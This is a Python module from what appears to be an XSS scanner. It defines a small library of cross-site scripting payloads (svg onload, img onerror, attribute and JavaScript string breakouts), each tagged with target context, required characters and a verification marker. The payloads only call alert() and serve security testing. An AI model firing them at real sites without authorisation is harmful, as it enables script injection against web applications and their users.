"""Structured payload library with provenance metadata.

Unlike the original flat *.txt lists, each payload declares the context(s) it
targets, the characters it REQUIRES to work, the technique, and a verification
marker slot ({MARK}). The engine uses `requires` against the character matrix
to drop payloads that cannot possibly fire in the observed context - this is
what prevents suggesting a <script> payload when < and > are HTML-encoded.

{MARK} is replaced with a unique token the browser verifier (later milestone)
watches for, so a confirmed execution is tied to this exact injection.
"""
from __future__ import annotations

from dataclasses import dataclass, field

from ..contexts import Context


@dataclass(frozen=True)
class PayloadDef:
    template: str                 # contains {MARK}
    contexts: tuple[Context, ...]
    requires: tuple[str, ...]     # chars that must survive literally
    technique: str
    note: str = ""

    def render(self, mark: str) -> str:
        return self.template.replace("{MARK}", mark)


# One curated, explainable set per context. Deliberately small and high-signal;
# the engine mutates/encodes as needed rather than relying on volume.
LIBRARY: list[PayloadDef] = [
    # --- HTML text ---
    PayloadDef("<svg onload=alert({MARK})>", (Context.HTML_TEXT, Context.HTML_COMMENT),
               ("<", ">"), "tag-injection", "SVG onload, no closing tag needed"),
    PayloadDef("<img src=x onerror=alert({MARK})>", (Context.HTML_TEXT, Context.HTML_COMMENT),
               ("<", ">"), "tag-injection", "classic img/onerror"),
    PayloadDef("<script>alert({MARK})</script>", (Context.HTML_TEXT,),
               ("<", ">", "/"), "script-tag", "only if raw script tags execute"),

    # --- double-quoted attribute ---
    PayloadDef('"><svg onload=alert({MARK})>', (Context.ATTR_DOUBLE,),
               ('"', "<", ">"), "attr-breakout", "close quote+tag, inject element"),
    PayloadDef('" autofocus onfocus=alert({MARK}) x="', (Context.ATTR_DOUBLE,),
               ('"',), "attr-event", "stay in tag, add event handler"),

    # --- single-quoted attribute ---
    PayloadDef("'><svg onload=alert({MARK})>", (Context.ATTR_SINGLE,),
               ("'", "<", ">"), "attr-breakout", ""),
    PayloadDef("' autofocus onfocus=alert({MARK}) x='", (Context.ATTR_SINGLE,),
               ("'",), "attr-event", ""),

    # --- unquoted attribute ---
    PayloadDef(" autofocus onfocus=alert({MARK}) ", (Context.ATTR_UNQUOTED,),
               ("=",), "attr-event", "space-delimited event handler"),
    PayloadDef("><svg onload=alert({MARK})>", (Context.ATTR_UNQUOTED, Context.TAG_NAME, Context.ATTR_NAME),
               (">", "<"), "attr-breakout", ""),

    # --- JS string contexts ---
    PayloadDef('";alert({MARK});//', (Context.SCRIPT_STRING_DOUBLE,),
               ('"',), "js-string-break", "terminate string, new statement"),
    PayloadDef('"-alert({MARK})-"', (Context.SCRIPT_STRING_DOUBLE,),
               ('"',), "js-expr", "expression break, survives some filters"),
    PayloadDef("';alert({MARK});//", (Context.SCRIPT_STRING_SINGLE,),
               ("'",), "js-string-break", ""),
    PayloadDef("'-alert({MARK})-'", (Context.SCRIPT_STRING_SINGLE,),
               ("'",), "js-expr", ""),
    PayloadDef("${alert({MARK})}", (Context.SCRIPT_TEMPLATE,),
               ("{", "}"), "template-literal", "interpolation inside backticks"),

    # --- raw script block ---
    PayloadDef("alert({MARK})", (Context.SCRIPT_BLOCK,),
               (), "js-inline", "already inside executable JS"),
    PayloadDef("</script><svg onload=alert({MARK})>", (Context.SCRIPT_BLOCK,),
               ("<", ">", "/"), "script-break", "escape the script element"),
]
